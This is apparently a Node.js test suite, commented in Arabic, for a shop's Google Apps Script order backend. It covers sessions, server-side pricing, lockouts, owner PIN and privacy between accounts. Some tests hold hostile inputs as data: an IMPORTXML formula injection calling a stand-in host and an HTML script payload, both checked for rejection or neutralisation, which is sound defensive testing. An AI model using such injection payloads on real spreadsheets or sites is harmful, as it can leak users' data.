import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import {
  loadService, seedUsers, seedOrders, seedSettings, pngDataUrl,
} from './helpers/apps-script.mjs';

const OWNER = '01027478579';
const CUSTOMER = '01000000001';
const OTHER = '01000000002';

function passwordHash(password, salt) {
  return createHash('sha256').update(`${salt}:${password}`, 'utf8').digest('hex');
}

function user(phone, password, extra = {}) {
  const salt = `salt-${phone}`;
  return { phone, hash: passwordHash(password, salt), salt, ...extra };
}

function serviceWith(overrides = {}) {
  const service = loadService(overrides);
  const users = overrides.users || [user(CUSTOMER, 'pass1234'), user(OTHER, 'other1234'), user(OWNER, 'owner1234', { role: 'owner' })];
  seedUsers(service.book, users);
  seedOrders(service.book, overrides.orders || []);
  seedSettings(service.book, overrides.settings || { delivery_fee: '20' });
  return service;
}

function login(service, phone, password) {
  return service.run('login', { phone, password });
}

function tokenFor(service, phone = CUSTOMER, password = 'pass1234') {
  const result = login(service, phone, password);
  assert.equal(result.ok, true, `login failed for ${phone}: ${result.error}`);
  return result.token;
}

function ordersRows(service) {
  const sheet = service.book.getSheetByName('الطلبات');
  const header = sheet.data[0];
  return sheet.data.slice(1).filter((row) => row && row[0]).map((row) => {
    const obj = {};
    header.forEach((name, index) => { obj[name] = row[index]; });
    return obj;
  });
}

/* ===== ١) الهوية والجلسة ===== */

test('createOrder بدون توكن بيترفض ومش بيسجل حاجة', () => {
  const service = serviceWith();
  const result = service.run('createOrder', {
    id: 'R-TEST0001',
    customer_phone: CUSTOMER,
    items: JSON.stringify([{ id: '1', qty: 2 }]),
  });
  assert.equal(result.ok, false);
  assert.equal(result.code, 'session');
  assert.equal(ordersRows(service).length, 0);
});

test('createOrder بتوكن منتهي/غير موجود بيقول إن الجلسة انتهت', () => {
  const service = serviceWith();
  const result = service.run('createOrder', {
    id: 'R-TEST0002',
    token: 'a'.repeat(64),
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, false);
  assert.equal(result.sessionExpired, true);
});

/* ===== ٢) السعر والكمية من السيرفر ===== */

test('السعر والاسم من الكتالوج مش من العميل', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-PRICE001',
    token,
    customer_name: 'عميل',
    customer_phone: CUSTOMER,
    city: 'كفر الشيخ',
    address: 'شارع ١',
    items: JSON.stringify([{ id: '1', name: 'اسم مزيّف', price: 0.01, qty: 2 }]),
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 30);
  assert.equal(result.total, 50);
  const [row] = ordersRows(service);
  assert.equal(row['اسم الصنف'], 'إكلير');
  assert.equal(Number(row['سعر الصنف']), 15);
  assert.equal(Number(row['الكمية']), 2);
});

test('صنف غير موجود أو غير متوفر بيترفض', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const missing = service.run('createOrder', { id: 'R-MISS0001', token, items: JSON.stringify([{ id: '999', qty: 1 }]) });
  assert.equal(missing.ok, false);
  const unavailable = service.run('createOrder', { id: 'R-MISS0002', token, items: JSON.stringify([{ id: '3', qty: 1 }]) });
  assert.equal(unavailable.ok, false);
  assert.match(unavailable.error, /غير متوفر/);
  assert.equal(ordersRows(service).length, 0);
});

test('الكمية خارج الحد (صفر، ٢١، ٠٫٣) بتترفض ونص الكيلو مقبول', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const half = service.run('createOrder', { id: 'R-HALF0001', token, items: JSON.stringify([{ id: '2', qty: 0.5 }]) });
  assert.equal(half.ok, true, half.error);
  [0, 21, 0.3].forEach((qty, index) => {
    const result = service.run('createOrder', { id: `R-QTY000${index}`, token, items: JSON.stringify([{ id: '1', qty }]) });
    assert.equal(result.ok, false, `qty ${qty} should fail`);
  });
  assert.equal(ordersRows(service).length, 1);
});

test('الطلب بيرتبط برقم صاحب الحساب مش رقم التوصيل', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-ADDR0001',
    token,
    customer_phone: '01111111111',
    city: 'القاهرة',
    address: 'عنوان تاني',
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, true, result.error);
  const [row] = ordersRows(service);
  assert.equal(row['هاتف الحساب'], CUSTOMER);
  assert.equal(row['هاتف العميل'], '01111111111');
});

test('نفس كود الطلب مرتين = طلب واحد', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const first = service.run('createOrder', { id: 'R-DUP00001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const second = service.run('createOrder', { id: 'R-DUP00001', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(first.ok, true);
  assert.equal(second.ok, true);
  assert.equal(second.duplicate, true);
  assert.equal(ordersRows(service).length, 1);
});

test('حد أقصى للطلبات لكل حساب في الساعة', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  let accepted = 0;
  for (let i = 0; i < 8; i += 1) {
    const result = service.run('createOrder', { id: `R-RATE000${i}`, token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
    if (result.ok) accepted += 1;
    else assert.equal(result.code, 'rate');
  }
  assert.equal(accepted, 6);
});

/* ===== ٦) حقن المعادلات ===== */

test('أي نص من العميل بيبدأ بـ = أو + أو - أو @ بيتحول لنص', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-FORM0001',
    token,
    customer_name: '=IMPORTXML("http://evil.test","//x")',
    city: '+20',
    address: '@SUM(A1)',
    notes: '-1+1',
    items: JSON.stringify([{ id: '1', qty: 1 }]),
  });
  assert.equal(result.ok, true, result.error);
  const [row] = ordersRows(service);
  assert.equal(row['اسم العميل'], '\'=IMPORTXML("http://evil.test","//x")');
  assert.equal(row['المدينة'], "'+20");
  assert.match(String(row['العنوان']), /^'@SUM/);
});

/* ===== ٤) صور التحويل ===== */

test('صورة التحويل بتتحفظ خاصة ومفيش أي مشاركة علنية', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const result = service.run('createOrder', {
    id: 'R-IMG00001',
    token,
    items: JSON.stringify([{ id: '1', qty: 1 }]),
    receipt_data: pngDataUrl(),
    receipt_name: 'transfer.png',
  });
  assert.equal(result.ok, true, result.error);
  assert.equal(service.shares.length, 0);
  assert.equal(service.createdFiles.length, 1);
  assert.equal(service.createdFiles[0].mime, 'image/png');
  assert.match(String(ordersRows(service)[0]['رابط الإيصال']), /drive\.google\.com/);
});

test('ملف مش صورة أو أكبر من ٢ ميجا بيترفض', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const html = `data:text/html;base64,${Buffer.from('<script>alert(1)</script>').toString('base64')}`;
  const fake = `data:image/png;base64,${Buffer.from('<html>not a png at all</html>').toString('base64')}`;
  const big = pngDataUrl(3 * 1024 * 1024);
  [html, fake, big].forEach((data, index) => {
    const result = service.run('createOrder', {
      id: `R-BAD0000${index}`, token, items: JSON.stringify([{ id: '1', qty: 1 }]), receipt_data: data,
    });
    assert.equal(result.ok, false, `payload ${index} should fail`);
  });
  assert.equal(service.createdFiles.length, 0);
  assert.equal(ordersRows(service).length, 0);
});

/* ===== ٧) طلباتي والإجمالي ===== */

test('myOrders بترجع الإجمالي وبتشوف الطلب حتى لو رقم التوصيل مختلف', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  service.run('createOrder', {
    id: 'R-TOTAL001',
    token,
    customer_phone: '01111111111',
    city: 'طنطا',
    address: 'شارع ٥',
    items: JSON.stringify([{ id: '1', qty: 3 }]),
  });
  const mine = service.run('myOrders', { token });
  assert.equal(mine.ok, true);
  assert.equal(mine.orders.length, 1);
  const [order] = mine.orders;
  assert.equal(order.id, 'R-TOTAL001');
  assert.equal(order.subtotal, 45);
  assert.equal(order.delivery, 20);
  assert.equal(order.total, 65);
  assert.equal(order.address.phone, '01111111111');
});

test('myOrders بتشوف صفوف قديمة ملهاش عمود هاتف الحساب', () => {
  const service = serviceWith({
    orders: [['R-OLD00001', '2026-12-01T10:00:00.000Z', 'قديم', CUSTOMER, 'كفر الشيخ', 'شارع ٢', 'cod', 'new', '1', 'إكلير', '15', '2', '', '', '', '', '']],
    users: [user(CUSTOMER, 'pass1234')],
  });
  // بنعيد بناء التبويب بعناوين قديمة من غير عمود «هاتف الحساب».
  const legacyHeaders = ['الكود', 'التاريخ', 'اسم العميل', 'هاتف العميل', 'المدينة', 'العنوان', 'الدفع', 'الحالة',
    'كود الصنف', 'اسم الصنف', 'سعر الصنف', 'الكمية', 'هاتف المندوب', 'اسم المندوب', 'خط سير المندوب', 'رقم التحويل', 'رابط الإيصال'];
  seedOrders(service.book, [['R-OLD00001', '2026-12-01T10:00:00.000Z', 'قديم', CUSTOMER, 'كفر الشيخ', 'شارع ٢', 'cod', 'new', '1', 'إكلير', '15', '2', '', '', '', '', '']], { headers: legacyHeaders });
  const token = tokenFor(service);
  const mine = service.run('myOrders', { token });
  assert.equal(mine.ok, true);
  assert.equal(mine.orders.length, 1);
  assert.equal(mine.orders[0].total, 50);
});

test('طلب حد تاني مش بيظهرش، و order.get مش بيرجّعه', () => {
  const service = serviceWith();
  const mine = tokenFor(service, CUSTOMER);
  const other = tokenFor(service, OTHER, 'other1234');
  service.run('createOrder', { id: 'R-PRIV0001', token: other, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  const list = service.run('myOrders', { token: mine });
  assert.equal(list.orders.length, 0);
  const single = service.run('orderGet', { token: mine, id: 'R-PRIV0001' });
  assert.equal(single.ok, false);
  assert.equal(single.code, 'notfound');
  const own = service.run('orderGet', { token: other, id: 'R-PRIV0001' });
  assert.equal(own.ok, true);
  assert.equal(own.order.total, 35);
});

/* ===== ٣) كلمة السر وقفل المحاولات ===== */

test('setPassword مش بتغيّر كلمة سر رقم مش صاحب الجلسة', () => {
  const service = serviceWith();
  const otherToken = tokenFor(service, OTHER, 'other1234');
  const forbidden = service.run('setPassword', { token: otherToken, phone: CUSTOMER, current: '', next: 'hacked123' });
  assert.equal(forbidden.ok, false);
  assert.equal(forbidden.code, 'forbidden');
  // رمز المالك لوحده مبقاش كفاية
  service.properties.set('OWNER_PIN_HASH', 'a'.repeat(64));
  const pinOnly = service.run('setPassword', { phone: CUSTOMER, pinHash: 'a'.repeat(64), current: '', next: 'hacked123' });
  assert.equal(pinOnly.ok, false);
  // صاحب الحساب بكلمة السر الحالية يقدر
  const own = service.run('setPassword', { phone: CUSTOMER, current: 'pass1234', next: 'newpass123' });
  assert.equal(own.ok, true, own.error);
  assert.equal(login(service, CUSTOMER, 'newpass123').ok, true);
});

test('قفل المحاولات بمهلة مش نهائي', () => {
  const service = serviceWith();
  for (let i = 0; i < 5; i += 1) login(service, CUSTOMER, 'wrong');
  const locked = login(service, CUSTOMER, 'pass1234');
  assert.equal(locked.ok, false);
  assert.match(locked.error, /محاولات كثيرة/);
  service.clock.now += 16 * 60 * 1000;
  const after = login(service, CUSTOMER, 'pass1234');
  assert.equal(after.ok, true, after.error);
});

/* ===== ٣) رمز المالك ===== */

test('تسجيل رمز المالك أول مرة محتاج كود الإعداد', () => {
  const service = serviceWith();
  const noCode = service.run('registerOwnerPin', { pin: '1234' });
  assert.equal(noCode.ok, false);
  service.run('setOwnerCode', 'SETUP-9911');
  const wrong = service.run('registerOwnerPin', { pin: '1234', setup_code: 'nope' });
  assert.equal(wrong.ok, false);
  const ok = service.run('registerOwnerPin', { pin: '1234', setup_code: 'SETUP-9911' });
  assert.equal(ok.ok, true, ok.error);
  assert.ok(service.properties.get('OWNER_PIN_SALT'));
  assert.ok(service.properties.get('OWNER_PIN_V2'));
  assert.equal(service.properties.get('OWNER_PIN_HASH'), undefined);
});

test('رمز المالك الصحيح بيرجّع توكن، والغلط بيقفل بمهلة', () => {
  const service = serviceWith();
  service.run('setOwnerCode', 'SETUP-9911');
  service.run('registerOwnerPin', { pin: '1234', setup_code: 'SETUP-9911' });
  const good = service.run('checkOwnerPinHash', { pin: '1234' });
  assert.equal(good.ok, true, good.error);
  assert.ok(good.token);
  const gate = service.run('ownerGate', { token: good.token });
  assert.equal(gate.ok, true);
  for (let i = 0; i < 5; i += 1) service.run('checkOwnerPinHash', { pin: '0000' });
  const locked = service.run('checkOwnerPinHash', { pin: '1234' });
  assert.equal(locked.ok, false);
  assert.equal(locked.locked, true);
  service.clock.now += 11 * 60 * 1000;
  const after = service.run('checkOwnerPinHash', { pin: '1234' });
  assert.equal(after.ok, true, after.error);
});

test('الهاش المحمول القديم لسه بيشتغل للتوافق بس بيدي علم', () => {
  const service = serviceWith();
  const legacy = 'b'.repeat(64);
  service.properties.set('OWNER_PIN_HASH', legacy);
  const result = service.run('checkOwnerPinHash', { pinHash: legacy });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.legacy, true);
  assert.equal(result.upgrade, true);
});

/* ===== التوكنات ===== */

test('التوكن بيتخزن في تبويب الجلسات بتاريخ انتهاء', () => {
  const service = serviceWith();
  const token = tokenFor(service);
  const sessions = service.book.getSheetByName('الجلسات');
  assert.ok(sessions, 'sessions sheet missing');
  const row = sessions.data.find((line) => line[0] === token);
  assert.ok(row);
  assert.equal(row[1], CUSTOMER);
  assert.ok(Number(row[3]) > service.clock.now);
  service.clock.now += 15 * 24 * 60 * 60 * 1000;
  service.cache.clear();
  const expired = service.run('myOrders', { token });
  assert.equal(expired.ok, false);
  assert.equal(expired.sessionExpired, true);
});

/* ===== العروض السارية على السيرفر ===== */

test('عرض نسبة ساري بيطبّق على السعر اللي بيتسجل', () => {
  const service = serviceWith({
    catalog: {
      ok: true,
      data: {
        items: [{ code: '1', name: 'إكلير', price: '100', unit: 'قطعة', available: '1' }],
        categories: [],
        offers: [{ code: 'o1', name: 'خصم', type: 'نسبة', value: '10', scope: 'كل المتجر', target: 'الكل', start: '2026-12-01', end: '2026-12-31', status: 'مفعّل' }],
        ads: [],
        settings: { delivery_fee: '20' },
      },
    },
  });
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-OFFER001', token, items: JSON.stringify([{ id: '1', qty: 2 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 180);
  assert.equal(ordersRows(service)[0]['سعر الصنف'], 90);
});

test('عرض منتهي أو مش مفعّل مش بيتطبق', () => {
  const service = serviceWith({
    catalog: {
      ok: true,
      data: {
        items: [{ code: '1', name: 'إكلير', price: '100', unit: 'قطعة', available: '1' }],
        categories: [],
        offers: [
          { code: 'o1', name: 'قديم', type: 'نسبة', value: '10', scope: 'كل المتجر', target: 'الكل', start: '2026-11-01', end: '2026-11-30', status: 'مفعّل' },
          { code: 'o2', name: 'موقوف', type: 'نسبة', value: '50', scope: 'كل المتجر', target: 'الكل', status: 'موقوف' },
        ],
        ads: [],
        settings: { delivery_fee: '20' },
      },
    },
  });
  const token = tokenFor(service);
  const result = service.run('createOrder', { id: 'R-OFFER002', token, items: JSON.stringify([{ id: '1', qty: 1 }]) });
  assert.equal(result.ok, true, result.error);
  assert.equal(result.subtotal, 100);
});
